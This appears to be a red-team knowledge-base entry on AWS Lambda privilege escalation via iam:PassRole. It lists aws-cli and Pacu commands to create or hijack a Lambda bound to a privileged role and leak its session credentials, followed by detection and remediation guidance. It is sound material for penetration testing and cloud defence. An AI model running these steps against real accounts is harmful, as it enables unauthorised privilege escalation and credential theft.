---
id: CLOUD-AWS-LAMBDA-PRIVESC
title: "AWS Lambda Privilege Escalation via iam:PassRole"
category: cloud
attack: ["T1648", "T1078.004"]
platforms: ["cloud"]
tags: ["aws", "lambda", "privesc", "passrole", "serverless"]
tools: ["aws-cli", "pacu"]
risk: high
---
# AWS Lambda Privilege Escalation via iam:PassRole

> **ATT&CK:** T1648, T1078.004 · **Category:** Cloud · **Platforms:** cloud · **OPSEC risk:** high

## Overview

A principal that can create or update Lambda functions and holds iam:PassRole for a more-privileged execution role can escalate to that role's permissions. By deploying (or re-pointing) a function to an admin-capable role and invoking it, your code runs with the execution role's credentials, which Lambda exposes to the handler via environment variables. Variants include overwriting the code of an existing privileged function or attaching a malicious layer. This is a classic AWS privesc path flagged by Pacu and PMapper.

## Commands

```bash
# Find execution roles you can pass; look for admin/broad policies attached.
aws iam list-roles --query 'Roles[].[RoleName,Arn]' --output table
# Create a function bound to the privileged role (needs lambda:CreateFunction + iam:PassRole).
aws lambda create-function --function-name <FN_NAME> --runtime python3.12 --role <PRIVILEGED_ROLE_ARN> --handler index.handler --zip-file fileb://function.zip --region <REGION>
# Run it; handler performs admin actions or prints os.environ to leak AWS_ACCESS_KEY_ID / AWS_SESSION_TOKEN of the role.
aws lambda invoke --function-name <FN_NAME> --payload '{}' --cli-binary-format raw-in-base64-out out.json --region <REGION>
# Hijack an already-privileged function instead of creating one (needs lambda:UpdateFunctionCode).
aws lambda update-function-code --function-name <EXISTING_FN> --zip-file fileb://payload.zip --region <REGION>
# Optional: adjust config/timeout so the payload has time to complete its actions.
aws lambda update-function-configuration --function-name <FN_NAME> --timeout 60 --environment 'Variables={KEY=val}' --region <REGION>
# Automated enumeration of functions and discovery of PassRole-based privesc paths.
pacu  # set_keys; run lambda__enum; run iam__privesc_scan
```

## Detection & OPSEC

CreateFunction, UpdateFunctionCode, UpdateFunctionConfiguration and Invoke are all CloudTrail management events (eventSource lambda.amazonaws.com), and the PassRole appears as an iam.amazonaws.com event tying the calling principal to the target role ARN. Function invocations and stdout land in CloudWatch Logs (/aws/lambda/<FN_NAME>), so a handler that dumps its own credentials is recorded. GuardDuty fires PrivilegeEscalation:IAMUser/AnomalousBehavior and flags execution-role credentials used from outside AWS (CredentialAccess / exfiltration findings). Very high-signal pattern: a newly created or just-updated function immediately invoked, combined with a PassRole to an admin role and first-seen API calls made by that role.

## Remediation

Strictly scope iam:PassRole with a Resource allowlist and an iam:PassedToService condition (lambda.amazonaws.com) so principals can only pass narrowly-scoped execution roles; never attach AdministratorAccess or broad managed policies to Lambda execution roles. Separate who can write function code/config from who can pass roles. Apply permission boundaries and SCPs to cap effective privilege, enable GuardDuty, and alert via EventBridge on CreateFunction/UpdateFunctionCode paired with PassRole and on execution-role credentials used off-platform. Review functions and roles with IAM Access Analyzer and run Pacu/PMapper in a pre-prod account.

## References

- https://attack.mitre.org/techniques/T1648/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-privilege-escalation/aws-iam-privesc/aws-lambda-privesc.html
- https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/

